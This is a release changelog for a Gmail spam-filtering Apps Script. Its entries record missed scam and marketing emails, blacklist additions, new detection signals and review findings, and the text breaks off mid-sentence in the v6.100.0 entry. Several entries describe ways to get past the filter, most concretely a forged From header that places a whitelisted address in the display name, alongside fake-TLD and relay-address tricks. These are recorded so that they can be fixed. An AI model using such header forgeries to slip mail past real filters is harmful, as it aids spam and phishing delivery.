# Changelog

Release history for the Apps Script source, newest first.

The source was a single `SpamDetector.gs` until the split recorded at the top of
this file; entries below that point name it, and were accurate when written.

This lived in the file's own header comment until v6.49.0, where it had grown to
459 lines — 11% of the source — and was actively misleading: three consecutive
entries described three incompatible designs for the same function, with nothing
marking which one was live. A reader could not tell the current contract from the
archaeology.

The header now carries only the current contract (purpose, execution flow, the
seven rules). Historical reasoning lives here, where being long is fine.

Each entry says *why*, not just what — these are mostly records of a specific
miss or incident and the reasoning that produced the fix. `git log` has the same
detail plus the diffs.

---

## v6.124.0

**Hide My Email no longer protects mail Gmail put in Spam, or a blacklisted store; ModeSens blacklisted.**

- Miss (2026-12-27): a ModeSens promo sat in Spam as KEEP_WHITELISTED and would have stayed forever.
  `privaterelay.appleid.com` is on the whitelist, but it is a transport shared by every sender that
  mails a Hide My Email alias, so the entry vouched for all of them.
- `whitelistEntryForSender()`: that entry no longer protects a message the Gmail API confirms is in
  Spam, and never protects a sender whose decoded origin is a full-domain blacklist entry. Other
  relay senders in the inbox stay protected.
- `privaterelay.appleid.com` mail in Spam is deleted 7 days after it ARRIVED, archived first, never sooner: the relay
  address makes real Dropbox or DocuSign mail look like an impostor, so signals do not shorten the
  wait. Relay mail already older than that goes on the first run. A blacklisted origin goes at once.
  Hide My Email mail that arrives as `...@icloud.com` was never whitelisted and is judged as before.
- Whitelisting a domain does not cover its Hide My Email mail once in Spam (the decoded origin can be
  forged); whitelisting the full relay address does. Whitelist entries now match whatever their
  capitals or surrounding spaces.
- Review of PR #53 found the inbox-message, impostor and capitals cases before release.
- `modesens.com` is a full-domain blacklist entry (Rule 1). Owner's choice; it deletes receipts too.

## v6.123.0

**Trade Signal Watch blacklisted; repeat mill operators recorded by name; the tests now read HTML-only mail as Gmail does.**

- Miss (2026-12-27): "The dollar reset happened in secret", Trade Signal Watch via Cyberimpact, judged
  clean and stamped SpamChecked. It is the third brand of Immersion Technologies LLC, whose
  footer had been in `tests/spam_examples` under morningstockadviser since April 2026 and was never
  made a Rule 13 needle.
- `tradesignalwatch.com` is a full-domain blacklist entry (Rule 12, behind the relay).
- `MILL_POSTAL_NEEDLES` gains the footer phrases of five operators that run several brands in the
  fixtures: Immersion Technologies, Terratrance Technologies, Finance & Investing Traffic, Platoon
  Marketing, Stark Media. A new brand that keeps the same footer phrase, sends List-Unsubscribe and has no
  history with the owner is caught by Rule 13 without a release; a reworded footer is not. Phrases,
  not bare names, where an unrelated firm could share the name (review tightened three of them).
- Test bug: `parse_eml()` counted `<style>` text as body words on HTML-only mail. This miss scored 595
  (caught by Rule 14) in the harness and 525 on its visible text, under the 550 bar. The harness now
  drops style, script, head and comments and decodes entities.
- Retraining `BAYES_TABLE` was measured and rejected: this mail reached 555, but seven spam fixtures
  fell below 550.

## v6.122.0

**Fake wallet "account review" notices corroborate Gmail's spam verdict.**

- Miss (December 2026): "Trust Info#59664" and "Ledginfo#59664", Trust Wallet / Ledger phishing sent
  through a real business's hacked newsletter account (DMARC pass). Gmail filed both as Spam; every
  signal scored zero, so they were set to wait out the 7-day grace. The sending domain belongs to
  the victim, so it is not blacklisted.
- Signal 20 `accountReviewLure`, Spam-folder corroboration only, no inbox rule, gated on sender
  history like Signal 19. Fires on (A) a wallet brand's copyright line + a confirm/verify/review ask
  + a display name borrowing the brand, from a host that is not the brand; or (B) a display name
  ending `<wallet brand> info#<digits>` + "routine review".
- Design review, before the mirror was built: the draft fired on `Ticket#48213`, `Order#10234`, a
  newsletter quoting the scam, a reseller, and a brand's helpdesk; round 2 added a bookkeeping firm
  called Ledger and `Patient Info #20391`. All are rows in the shared table
  `tests/account_review_cases.json`, run through the shipped JS and the Python mirror.
- Two rebuilt, scrubbed fixtures in `spam_folder_examples/`.

## v6.121.0

**Casino-affiliate offers corroborate Gmail's spam verdict; bonus224.com blacklisted.**

- Miss (2026-12-12): "Test - • Act Fast, Win Big" from `ForYou@bonus224.com` (SendGrid), a Sportsbet.io
  "50 free spins ... 15x wagering" affiliate mail, landed in Gmail Spam and scored ZERO on every signal,
  so it was set to wait out the 7-day grace.
- `bonus224.com` is a full-domain blacklist entry: Rule 1 deletes it on the From address alone.
- Signal 19 `gamblingPromo`: a free/bonus-spins or no-deposit offer AND its terms (an `<N>x wager`
  multiplier, a wagering requirement, or a responsible-gambling line) in one view of the text.
  Spam-folder corroboration only, no inbox rule, so it only ends the grace early for mail Gmail
  already filed as spam (archive written first). Catches the next domain the mailer moves to.
- Review (PR #50): gated on sender history in the Spam-folder review like Rules 13/14 (a casino the
  owner really uses keeps its grace); hyphenated `free-spins`; rollover/playthrough and `wager x35`
  multipliers; `[0-9]` instead of `\d` (Python's `\d` matches non-ASCII digits); `extra spin` dropped;
  the Python HTML view mirrors `replaceAngles()` (the regex was 3.8 s on 100 KB of `<`); affiliate link,
  referral code and SendGrid ids scrubbed from the fixtures.
- Fixtures: the real mail (scrubbed) in `spam_examples/`, and the same mail from an unlisted domain
  in `spam_folder_examples/`. Shared direct table `tests/gambling_promo_cases.json` runs through the
  shipped JS and the Python mirror.

## v6.120.0

**The blacklist sees through Apple Hide My Email.**

- Miss (2026-11-30): a True Sanity "Cyber Monday: 15% off, today only" email reached Gmail Spam a day
  after v6.119.0 blacklisted `truesanity.com`. It was sent to an Apple Hide My Email alias, and Apple
  rewrites the sender to `info_at_truesanity_com_<token>_<token>@icloud.com`, so the From host was
  `icloud.com` and the blacklist matched nothing.
- Fix: `appleRelayOriginHost()` decodes the origin host from an `icloud.com` or
  `privaterelay.appleid.com` sender (the last `_at_`, 2+ host labels, exactly two trailing tokens; any
  other shape decodes to nothing). Signal 1b matches FULL-DOMAIN blacklist entries against it, so Rule 1
  deletes as it would for the direct sender.
- Only the `icloud.com` path is live: `privaterelay.appleid.com` is still in `DEFAULT_DOMAINS.legitimate`, so the
  whitelist returns first (the known, deferred Apple-relay whitelist hole). The decoder supports it for when
  that entry goes. The production whitelist does NOT cover `icloud.com` (the Spam Folder tab shows the
  reported email as not whitelisted).
- Review of PR #49 found no constructible false positive (20,000-address JS/Python fuzz, zero
  disagreements). Residual risk: a future single-token Apple format would decode `x_at_d_com_au_tok`
  as `d.com`.
- Blacklist only, never the whitelist: anyone can register `x_at_chase_com_a_b@icloud.com`, so the
  decoded host proves nothing about the sender. Forging it can only get the forger's own mail deleted.
- Tests: a decode table in both `test_link_graph.js` and the Python suite, and a scrubbed fixture
  (`True Sanity - Apple relay Cyber Monday.eml`). Removing the JS hook fails Phase 7 parity; removing
  both fails the fixture.

## v6.119.0

**True Sanity blacklisted.**

- Miss (2026-11-28): two True Sanity emails ("Your 11% is on", "15% off + a free gift, now until Sunday
  1pm") landed in Gmail Spam and scored ZERO on every signal, so they waited out the 7-day grace. The
  owner reports the sender as spam. `truesanity.com` is a Shopify jewellery store mailing through Klaviyo
  (`send.truesanity.com`) and Shopify Email (`mailerttc.truesanity.com`).
- Fix: `truesanity.com` is a full-domain blacklist entry, so Rule 1 deletes on the From address alone
  (v6.108.0). No content rule was changed: this is an ordinary retail promo, and any vocabulary that
  caught it would delete every store's mail.
- Fixture: `tests/spam_examples/True Sanity - Your 11% is on.eml` (scrubbed: recipient, bounce token,
  List-Unsubscribe and Klaviyo tracking links).

## v6.118.0

**Career-Growth cold-outreach mill blacklisted; Rule 12 also catches a listed brand behind a burner sending domain.**

- Miss (2026-11-24/25): two "Sam Oke, Founder & Recruiter, Career-Growth.co" emails, AI-written flattery and
  placement pitches, scored ZERO on every signal and sat in Gmail Spam waiting out the 7-day grace. They
  send from a throwaway domain (`careergrowthprogress.com`, Sender.net, not a bulk fingerprint) and point
  Reply-To at the brand (`career-growth.co`). Both domains are now full-domain blacklist entries (Rule 1).
- Signal 15 (Rule 12) gains a second sender shape, BURNER: List-Unsubscribe mail from a host that is not
  free mail, a throwaway tenant or a shared sending service, on a registrable root different from the
  Reply-To's, with the SAME persona name on From and Reply-To ("Sam Oke" on both), where the Reply-To is a
  full-domain blacklist entry shipped in source. The burner rotates; the brand and persona it replies
  from do not, so the next `careergrowthhq.com` is deleted without a release.
- Review round 1 declined a general "brand + filler" burner-domain signal: 23 constructed legitimate pairs
  (disneyplus/disney, dropboxmail/dropbox, redcrossblood/redcross, roberthalftalent/roberthalf), 21 fired.
- Review round 2 built nine kinds of legitimate mail the first build deleted: mail ABOUT a listed mill from a
  platform (Stripe/Paddle receipt or refund, help-desk reply, Calendly or form notice, a Mailman list on its
  own domain, a co-send). The persona test stops all nine; each is pinned in both suites. Runtime blacklist
  entries are not read by BURNER, so an entry added in the editor never widens to "any mail replying to it",
  nor (Rule 12 is in `RECHECK_DELETE_RULES`) to mail already read. Fixed a stale comment that said the
  recheck only holds Rule 12.
- Known gaps, pinned: no Reply-To name, a different Reply-To name, a non-Latin name, dotless entries.
- `isSharedSenderHost()` and `hostOnList()` split out of `labelHistoryRefused()`; direct tables for
  them and `registrableRoot()` in both languages.

## v6.117.0

**`dmarcPassFor()` reads a quoted `header.from="…"`; direct tests for the v6.110/v6.112 helpers.**

- Bug (found by the new tests): a quoted `header.from` value read as empty, so DMARC "failed" and a
  filed sender lost its Rule 14 label history. Gmail writes the value unquoted, so no mail was
  affected; `dkimIdentityDomain()` already skipped the quote.
- Tables for `isUnknownTld`, `dmarcPassFor` (ARC lines skipped, first header only, body lines
  ignored), `userLabelSearchTerm` and `labelHistoryRefused` (suffix vs lookalike), which had only
  indirect coverage.
- Removed: `purgeShadowLeftovers()` no longer looks for `RUN_NOW_PENDING_AT`; it ran on every
  version change since v6.113.0, so the property is gone.

## v6.116.0

**Cleanup, no behaviour change.**

- `scriptOwnLabels()` is built on `historyExcludedLabels()` instead of repeating the same four
  labels (the two lists could drift; a test pins the six names).
- docs/index.html describes Signal 18 (fake-TLD sender, Spam folder only) and Rule 14's
  label history.
- Outside the repo: the old v6.11.0 versioned deployment was archived; the runner OAuth client
  file moved from ~/Downloads to ~/.config/clasp-runner/.

## v6.115.0

**Run the latest code on demand, and prove it is the latest: `python3 scripts/run_now.py`.**

- `scriptVersion()` (Maintenance.gs) returns the executing `SCRIPT_VERSION`. `scripts/run_now.py`
  calls it through the Apps Script API (`clasp run --user runner`, devMode), refuses unless it
  equals the local version, then runs `processInbox()`.
- Why the check: v6.111.0's on-demand path silently ran a frozen version. Before this release
  the guard was run against prod and refused ("Script function not found: scriptVersion").
- Setup done 2026-11-24: script moved to the standard Cloud project spam-detector-486300 (Apps
  Script, Gmail, Drive, Sheets APIs enabled), Desktop OAuth client, `runner` clasp login, one
  API-executable deployment (never updated: devMode runs the latest pushed code).

## v6.114.0

**The script can be run on demand through the Apps Script API, by its owner only.**

- Why: after a deploy the owner wants the new code run at once, not at the next 10-minute
  trigger. `clasp run processInbox` (devMode: the latest pushed code) is the on-demand path;
  v6.111.0's web-app trigger ran a frozen version and was removed in v6.113.0.
- `appsscript.json` gains `"executionApi": {"access": "MYSELF"}`: only the owner can call it,
  and it adds no scope. Calling it also needs the script on a standard Google Cloud project, an
  API-executable deployment, and a clasp login through that project's OAuth client.

## v6.113.0

**Removes the v6.111.0 run-now web app: it ran the frozen version, not the latest code.**

- What happened: after v6.112.0 deployed, the run the web app scheduled (05:05Z, 2026-11-24)
  reported v6.111.0, while the editor-created 10-minute trigger ran v6.112.0 at 05:08Z. A trigger
  created by a versioned web-app execution runs that deployment's version. v6.111.0's premise
  ("installable triggers run the latest pushed code") was true only of the editor-created trigger,
  and was inferred, not tested.
- Harm: none. The old-code runs deleted nothing (Raw Log checked); they ran the rules that had
  been live minutes earlier. The deployment was deleted and the `RUN_NOW_URL` secret removed the
  same morning, before this release.
- Removed: `doGet()`, `runNowTrigger()`, `runNowKeyMatches()`, `sha256Hex()`, their constants and
  tests, CI's "Start a run now" step, the `webapp` manifest block and the `script.scriptapp`
  scope (narrowing scopes needs no re-authorisation). `purgeShadowLeftovers()` deletes the
  leftover `RUN_NOW_PENDING_AT` property.
- A deploy again waits for the 10-minute trigger (or a manual Run in the editor).

## v6.112.0

**Rule 14 counts mail you filed under your own Gmail labels as history with the sender.**

- Why: on 2026-11-18 Rule 14 deleted a BetaKit issue from a new author (alex.riehl@); the owner
  files BetaKit under a label, but the exact-address and domain+name gates both missed it.
- `senderHasUserLabelHistory()` (Verdict.gs), asked last by `senderHistoryGate()`: history when
  messages from the EXACT sender host, older than 2 days, sit in threads carrying one of the
  user's own labels on 3+ different days in the last 5 years, or 2+ with one in the last 365
  (round 2: a flat 365-day window denied BetaKit itself, whose filed issues are ~18 months old) (the script's six are excluded:
  SpamChecked is a user label to Gmail and is on ~2,770 threads), AND the judged message passes
  DMARC aligned to that host (first Authentication-Results header only).
- Never for free mail, throwaway tenants, `BLACKLIST_REFUSED_HOSTS`, the new
  `SHARED_SENDER_HOSTS` (beehiiv, ConvertKit, Mailchimp's list-manage, ...; 77 Reading threads
  came from mail.beehiiv.com) or `LABEL_HISTORY_REFUSED_DOMAINS` (Motley Fool, Stockhouse: the
  owner keeps their pitches deletable; onlineinvestingdaily.com, a mill with one issue filed). Suffix match, checked before any lookup.
- Review (PR #41) built each failure: has:userlabels matching everything, 2018-filed Motley Fool
  pitches, shared-ESP tenants, Gmail filters labelling a mill's first mail, spoofed From.
- Known limits: a mill on its own domain whose mail a user FILTER labels can earn history after
  three harmless issues (closing it needs the filter-reading scope, not taken); a filed sender
  with no DMARC record is denied.
- `HISTORY_LOOKUP_BUDGET` 6 -> 9 (a new sender can spend three lookups). Cache key `HIST_L_<host>`.
- None of the 7 Rule 13/14 deletions in the Raw Log would have been spared.

## v6.111.0

**A deploy starts a run within about a minute instead of waiting up to 10 for the trigger.**

> **Superseded: this did not work.** The run it scheduled executed the web app's frozen version,
> not the latest code; removed in v6.113.0. The "installable triggers run the latest pushed code"
> premise below holds only for the editor-created trigger. On-demand runs: v6.115.0 `scripts/run_now.py`.

- Why: after v6.110.0 deployed, the two scam emails it targeted sat in Spam until the next
  10-minute trigger; the owner had to click Run by hand.
- `doGet()` (Maintenance.gs) is a web app (`appsscript.json` `webapp`, executes as the owner,
  anonymous access) gated by a 256-bit key; only its SHA-256 (`RUN_NOW_KEY_SHA256`) is in source.
  With the key it schedules a one-shot `runNowTrigger` (at most one pending), which deletes itself
  and calls `processInbox()`.
- Why a trigger and not a direct call: a web app serves a frozen VERSION of the code, and
  refreshing it on each release would use up the 200-version project limit (versions can only be
  deleted by hand). Installable triggers run the latest pushed code, so the frozen `doGet()` never
  needs updating.
- CI's verify-prod opens `RUN_NOW_URL` (GitHub secret) before polling; it never fails the job.
- New scope `script.scriptapp` (ScriptApp triggers): the owner re-authorises once in the editor.

## v6.110.0

**A From address and unsubscribe link on top-level domains that do not exist corroborate Gmail's spam verdict.**

- Why: two copies of "🔴 IMMEDIATE ACTION REQUIRED: Your Photos & Videos Are at Risk of Permanent
  Deletion!" from `Cloud-Storage <alert-143-23903@nsnvy.ymv>` (and `@ixfnz.qkx`) sat in the Spam
  folder awaiting the 7-day grace: only FEAR fired. `.ymv` and `.qkx` are not in the IANA root
  zone; the mill sends from real `.my.id` / `.web.id` hosts and invents the From and unsubscribe
  hosts. The existing "Storage 100% Full" fixture (`plisc.ivz`) is the same mill.
- Signal 18 `fakeTldSender` (`fakeTldSender()` in Text.gs) needs all three: the From domain's TLD
  is in neither `IANA_TLDS` (snapshot 2026112201, 1435 TLDs, Domains.gs) nor `PRIVATE_TLDS`;
  List-Unsubscribe has at least one http(s)/mailto host and EVERY one is also on an unknown TLD;
  and no `dkim=pass` in any Authentication-Results header is aligned with the From domain. It
  abstains once the snapshot is over `TLD_SNAPSHOT_MAX_AGE_DAYS` (365) old.
- STRONG in `hasCorroboratingSignal()`; NO inbox rule. The first design (PR review) also had an
  inbox Rule 15 (fake TLD + one behaviour) and made the From TLD alone strong: the reviewer built
  NAS, UPS, Nagios, Fail2Ban, Proxmox and German AD (`.intern`) alerts on private suffixes no list
  can enumerate (`.lab`, `.hq`, `.novalocal`, ...) that it would have deleted. Self-hosted mail has
  no List-Unsubscribe; a domain that does not exist cannot pass aligned DKIM, while a real sender
  on a TLD delegated after the snapshot does.
- Known evasion: put a real domain in From. To refresh the snapshot, replace `IANA_TLDS` from
  https://data.iana.org/TLD/tlds-alpha-by-domain.txt and bump `TLD_SNAPSHOT_DATE`.

## v6.109.0

**Every user-added blacklist entry is vetted before it can delete mail.**

- Why: since v6.108.0 a full-domain entry convicts under Rule 1 with no bulk fingerprint, and
  Rule 1 permanently deletes. One mistaken `addToBlacklist('gmail.com')` would have deleted every
  non-bulk email from Gmail users. The PR #37 reviewer named the gap; the owner asked for it.
- `normalizeBlacklistEntry()` (Domains.gs): trims, lowercases, removes zero-width characters,
  strips leading/trailing dots and a leading `@`. Refuses: an entry matching any
  `FREE_MAIL_DOMAINS`, `THROWAWAY_TENANT_DOMAINS` or new `BLACKLIST_REFUSED_HOSTS` host (Google
  Groups, Substack, ESPs, Apple relay, ...), tested with `addressMatchesDomain` itself so dotless
  `gmail` counts; a public-suffix shape (`co.uk`); a dotless entry under 8 characters (host
  substring: `news`, `mail`); whitelist overlap in either direction; malformed input.
- Review of PR #38: help-desk, signing, commerce, meeting and hosting platforms added to the
  refused hosts (Zendesk, Freshdesk, Help Scout, DocuSign, Shopify, Eventbrite, Squarespace, Slack,
  Zoom, Blogspot, WordPress); common dotless words (`newsletter`, `notifications`, ...) refused;
  public-suffix shape widened (`ltd.uk`, `k12.ca.us`). A TENANT of a shared platform
  (`scamco.onmicrosoft.com`) is accepted: it matches that tenant only. The gate runs per entry
  outside the JSON try; if the whitelist cannot be read, user entries are skipped.
- Applied in `addToBlacklist()` (refuses and logs) AND in `getBlacklist()` on every stored entry,
  because the Script Property can be edited by hand. A refused stored entry is dropped: a miss,
  never a delete. A normalised entry that used to fail closed by accident (uppercase, leading dot)
  now matches as intended. `removeFromBlacklist()` normalises its argument the same way.
- Shipped defaults are not filtered at runtime (they are reviewed in source); a test asserts every
  one passes the gate. Detection is unchanged for the shipped lists, so the corpus and parity are
  unaffected.
- Fault-injected: bypassing the gate fails 35 disposition assertions.

## v6.108.0

**Rule 1 convicts a sender on a full-domain blacklist entry on its own; it no longer also needs a bulk-provider fingerprint.**

- The miss: "Important: Mission X Alert" from `the@liberty.republicsignal.com` sat in the inbox on
  2026-11-20. `republicsignal.com` has been blacklisted since v6.95.0 and Signal 1b matched it, but
  Rule 1 was "bulk AND blacklisted" and the mill had moved from Iterable/SES to HubSpot
  (`bf10x.hubspotemail.net`), which is not in `BULK_EMAIL_FINGERPRINTS`. Nothing else reached a
  rule (one clickbait hit, one fear hit). Requiring bulk let any blacklisted mill escape by
  changing ESP.
- A DOTLESS entry (`investorplace`, `financebuzz`, ...) still needs bulk. It is matched as a
  substring of the host, so alone it would also delete `bob@investorplacement.co` (review of
  PR #37). New signal `blacklistedSenderDomain` (Python `blacklisted_sender_domain`) records a
  full-domain match; Rule 1 = `blacklistedSender && (bulkEmailService || blacklistedSenderDomain)`.
  The exhaustive cascade sweep grows to 19 booleans.
- Not fixed by adding HubSpot to the bulk fingerprints: bulk is the precondition of Rules 1-3, and
  many legitimate newsletters send through HubSpot.
- Signal 1b is unchanged: it matches the extracted From ADDRESS (never the display name), with
  strict host matching for full-domain entries and host-only substring matching for the dotless ones.
  The whitelist is still checked first. Rule 1 still deletes behind the Drive-archive gate, and is
  still in `RECHECK_DELETE_RULES`, so a blacklisted sender's mail from the last 2 days that the
  script stamped is now deleted by the post-deploy recheck (that is how today's email goes).
- Fixture: `tests/spam_examples/Republic Signal - Important: Mission X Alert.eml` (scrubbed).
  Tests in `test_disposition.js` pin the HubSpot case end to end. With the old rule restored, the
  fixture and 3 disposition assertions fail; treating every entry as a full domain fails the
  `investorplacement.co` assertion.

## v6.107.0

**Cleanup: one restore path, one Signal 16 fold, no "SHADOW" names, a restored thread is never re-held.**

- `restoreFromArchive()` and its `RESTORE_MESSAGE_IDS` Script Property are removed. The Sheet's Restore
  tab (v6.105.0) is the one way in; the per-message work (`restoreOneFromArchive()`) is unchanged.
- `foldAdText()`: the text fold Signal 16 (a) and `millPromoCredit()` (Signal 16 (c)) each wrote out
  is now one function, mirrored by `_fold_ad_text()`. Same output; parity and the fixtures agree.
- History cache keys are `HIST_` (were `SHADOW_HIST_`, from the removed observer).
  `purgeShadowLeftovers()` now deletes every old-prefix key on this deploy, so the gate re-asks each
  sender once; an exhausted lookup budget is "unknown" (not convicted, retried), as always.
- The post-deploy recheck skips a thread that holds a `SpamRestored` message. Its query already
  excluded the label, but Gmail matches a thread when any message matches, so a later reply brought
  a restored thread back and the restored email (messages[0]) could be held out of the inbox again.
- `scripts/watch_deploy.py` retries through network errors ("connection reset by peer" killed it
  mid-deploy) and gives up, loudly, only after ~5 minutes of consecutive failed polls.

## v6.106.0

**The shadow observers are removed.**

The log-only observers of v6.91.0-v6.96.0 (theme counts, `postal=` / `unsolicited` / `ctarep` /
`doclure` tags, the Shadow tab and its self-test) never decided anything. The owner wants rules that
act, not logs ("no shadow junk", 2026-11-06), and they spent the same history-lookup budget Rules 13
and 14 use to decide deletes. Removed: `observeShadow()`, `SHADOW_THEME_PATTERNS`,
`SHADOW_CTA_REPEAT_MIN`, `plainTextUrls()`/`normalizeRepeatUrl()`/`repeatStats()`, `docLureHost()` and
the DOC_LURE data, `queueShadowRow()`/`shadowSelftestRow()`/`flushShadowRows()`. Kept and renamed: the
history lookup the gate uses (`SHADOW_HISTORY_BUDGET` -> `HISTORY_LOOKUP_BUDGET`); the cache keys keep
their `SHADOW_HIST_A` prefix so cached answers survive. New one-off `purgeShadowLeftovers()` (on a
version change): deletes the observer's per-domain history keys, its self-test markers and the Sheet's
"Shadow" tab. No verdict, label or delete changes: the observer could not affect any.

## v6.105.0

**False positives are restored from a "Restore" tab in the Sheet, on the 10-minute trigger.**

v6.103.0's `restoreFromArchive()` needed the owner in the Apps Script editor: set a Script Property,
pick the function, click Run. The owner designs and steers; restoring should not need his hands.
New maintenance step `processRestoreRequests()` (first in the cycle): any row in the Spam
Intelligence Sheet's "Restore" tab with a Gmail message id in column A and an empty Status is restored
from its Drive archive, and RESTORED or FAILED (with the reason) is written back. The tab is created on
first run with column A as plain text, so an all-digit id is not rounded. At most 10 per run; one Sheet
read when nothing is pending. The per-message work is shared with `restoreFromArchive()`
(`restoreOneFromArchive()`), unchanged: same lookup in Detected/, False Negatives/, Spam Folder/, same
labels, so the recheck cannot delete it again.

## v6.104.0

**A whitelisted address written into the display name no longer exempts a sender from detection.**

Found by the adversarial review of PR #32. `extractEmailAddress()` returned the FIRST `<...>` in
the From header, so `"FinRiseX <news@betakit.com>" <team@your.finrisex.com>` was read as
betakit.com: whitelisted, and `collectSignals()` skipped every signal. Reproduced in the shipped JS
with a Rule 1 mill mail (bulk + blacklisted finrisex.com) that was judged clean. Any whitelisted
domain worked, and the whitelist is public in this repo.

- `extractEmailAddress()` now takes the `<...>` that ENDS the header (the RFC 5322 angle-addr),
  falling back to the old first-`<...>` and bare-token rules. Every caller benefits: blacklist,
  history gate, logs.
- `whitelistEntryForFrom()` (both `collectSignals()` and `isWhitelistedSender()`): only an
  UNAMBIGUOUS From header can be whitelisted, exactly one `<...>` ending the header, or a bare
  address with no angle brackets. Two angle-addrs, an angle-addr inside a comment
  (`team@mill.example (FinRiseX <news@betakit.com>)`) or a stray `<`/`>` is judged like any other
  mail. Addresses in the display name are ignored, not counted: a first draft that required every
  address in the header to be whitelisted withdrew the exemption from the owner's ezyvet receipts,
  `"Madison (missioncreekah@gmail.com)" <no-reply@app.ezyvet.com>`, which the Spam-folder review
  would then have deleted (caught by review). Checked against the owner's real mail from every
  whitelisted domain: no display name contains `<` or `>`.
- Mirrored in the Python harness; the extraction fuzz spec in test_link_graph.js was updated to the
  new rule (50,000 inputs, 0 mismatches). Both guards fault-injected in JS and Python.

## v6.103.0

**Rule 14's no-history gate also recognises a known publisher writing from a new address; deleted false positives can be restored.**

On 2026-11-18 Rule 14 permanently deleted "Why 🇨🇦 tech is standing against Bill C-22 (The BetaKit
Newsletter)". Its score was 601 against the 550 bar, from ordinary tech-news words (*could, company,
make, world, investors, government, finance, dollar*): the documented weakness of a long editorial
newsletter. The gate that should have spared it is keyed on the exact sender ADDRESS. The owner reads
and labels BetaKit from `newsletter@betakit.com`; this issue came from `alex.riehl@betakit.com`, so it
looked like a stranger.

- **Gate (`senderHasNamedDomainHistory`, Verdict.gs).** When the exact address has no history, the gate
  now also asks: has the owner READ mail more than 2 days old from this EXACT domain under this EXACT
  (normalised) display name? Every Gmail hit is re-checked in code: exact host (Gmail's `from:` also
  matches subdomains), same `headerDisplayName()`, read, older than 2 days, not the message being
  judged. Domain alone stays rejected for the reason it was rejected in v6.100.0: a mill on a shared ESP
  domain would inherit another tenant's history. Requiring the same display name keeps that history
  the tenant's own. Accepted weakness: a mill that keeps one display name across rotating addresses is
  spared once the owner has read one of its mails that survived 2 days. A spent lookup budget is
  "unknown" (not convicted, retried), as before. Cached 3 days, like the address answer.
  Mail the script itself labelled (`SuspectedSpam`, `Phishing`, `SpamDetectorPurge`, `SpamMissed`)
  is never history, on this path or the exact-address one: the review of PR #32 reproduced one held
  Trend Watchers Lab message vouching for every later rotating address under that name. The history
  lookup budget rises from 3 to 6, since a new address now spends two lookups.
- **Whitelist:** `betakit.com`.
- **`restoreFromArchive()`** (Maintenance.gs, run by hand): re-inserts the Drive archive of each
  full 16-digit message id in the Script Property `RESTORE_MESSAGE_IDS` (searched in `Detected/`,
  `False Negatives/` where the recheck archives, and `Spam Folder/`) into the inbox with
  `Gmail.Users.Messages.insert` (no re-scan, original date), read, labelled `SpamChecked` and
  `SpamRestored`. The post-deploy recheck now skips `SpamRestored`, so the rule that deleted it cannot
  delete it again. Short, ambiguous or non-hex ids are refused; failures stay in the property for a retry.

Every new guard was fault-injected (removed one at a time) and turned the suite red.

## v6.102.0

**Rule 13 also convicts a "Sponsored Content" block that credits two paid-promo publishers.**

v6.101.0 caught the Monevex ad by its domain and its operator's legal name: both are things
the mill can change before the next send. The Rule 14 retrain would have memorised it
(temporal holdout: 396 and 421 against a 550 bar, trained without it), so it was not shipped.
What the mill does not rotate is the ad slot it sells: a "Sponsored Content" block crediting
publishers such as Brownstone Research, Weiss Ratings, Paradigm Press and The Oxford Club.

Signal 16 gains condition (c): a line that folds to exactly "Sponsored Content" (a heading, not
a sentence), followed by TWO distinct `MILL_PROMO_PUBLISHERS` after it, on List-Unsubscribe mail.
It inherits Rule 13's exact-address no-history gate, 5-per-run delete cap and Drive archive. The
owner wants no mail from these publishers at all, so their own lists are not exempt.

Two review rounds constructed 23 legitimate emails against earlier drafts (two names anywhere; one
name after "sponsored by"; any "sponsored content" phrase plus a From-line exemption): up to 11
were deleted (news digests naming two firms, an event "sponsored by Weiss Ratings", disclaimers
such as "No sponsored content appears in this email"). Under the shipped design all of those are
kept; what still fires is the publishers' own mail (wanted) and a third-party newsletter running a
Sponsored Content block with two of their ads, which the history gate spares only if you read it.

Signal 16 fires on 25/67 spam, 0/39 ham, 0/8 scam. On today's fixtures (c) only adds Monevex,
which v6.101.0 already convicts; it exists for this mill's next brand. Recovery: Raw Log, Rule 13,
Drive link.

## v6.101.0

**Blacklist `monevex.com` and match the Alpha One Marketers LLC mill by its legal name.**

"Tesla stopped making the Model S in May" (From "Elon's car factory via Monevex Team",
SES via Iterable) landed in Gmail's Spam folder and scored only bulk + one fear hit, so it
did not corroborate and was waiting out the 7-day grace period; in the inbox it would have
passed. Its footer, "(c) 2026 Alpha One Marketers LLC", 254 Chapman Rd Ste 208 Newark DE, is
the same operator as the sharpedgelab.com and globalaxisintel.com fixtures: a third brand.

- `monevex.com` added to the blacklist (Rule 1 in the inbox; a strong corroborator in Spam).
- `alpha one marketers llc` added to `MILL_POSTAL_NEEDLES`, so Rule 13 (needle +
  List-Unsubscribe, no-history gate, deletes behind the Drive archive) catches the next brand
  without a release. The Chapman Rd address itself stays out: it is a registered-agent address.
- Fixture: `tests/spam_examples/Tesla stopped making the Model S - Monevex.eml` (scrubbed).

## v6.100.0

**Rules 13 and 14 now DELETE, behind the Drive-archive gate, instead of archiving under a label.**

v6.98.0 and v6.99.0 shipped them as quarantine because their evidence is weaker than the blacklist rules'.
The owner's standing instruction is that spam rules delete and log to the sheet, not archive: quarantined mail
still sits in the mailbox and, in practice, still lets spam through. Rules 11 and 12 already work that way, and
Rules 13 and 14 now do the same.

- **What happens to a match.** The raw message is written to the Drive archive FIRST; only if that succeeded is the
  message permanently deleted (`batchDelete`), and a Raw Log row records the rule, sender, subject and the Drive
  link. If the archive fails, the message is quarantined instead, never deleted (the gate is unchanged).
- **`DESTRUCTIVE_RULES`** gains Rules 13 and 14; `QUARANTINE_RULES` is back to Rules 7 and 9.
- **`RECHECK_DELETE_RULES`** gains Rules 13 and 14, so mill mail already in the inbox when a fix deploys is archived
  and deleted by the post-deploy recheck (single-message threads only, archive first, as for Rules 1, 11 and 12), not
  held. A Rule 14 candidate whose sender has history is never deleted by the recheck either.
- **`hasCorroboratingSignal()`** counts both as strong again, restoring the pinned invariant that every inbox
  conviction also corroborates a Gmail Spam verdict (they were exempt only while they quarantined).
- **Recovery is manual and real, and worth stating.** A wanted email caught by Rule 13 or 14 is gone from Gmail; the
  copy is `Spam Intelligence/Detected/<timestamp>_<id>.eml` in Drive (`False Negatives/` when the post-deploy recheck deleted it), found through the Raw Log row's link; the file name carries no sender, so use the row. The
  evidence for Rule 14 is the weakest of any deleting rule: a final adversarial review made 10 of 10 dense,
  table-aware marketing emails reach the old bar of 500, and the bar is 550 (the six recent misses score 587 to 609).
  It is gated by "List-Unsubscribe present" and "no history with that exact sender address", but a long marketing
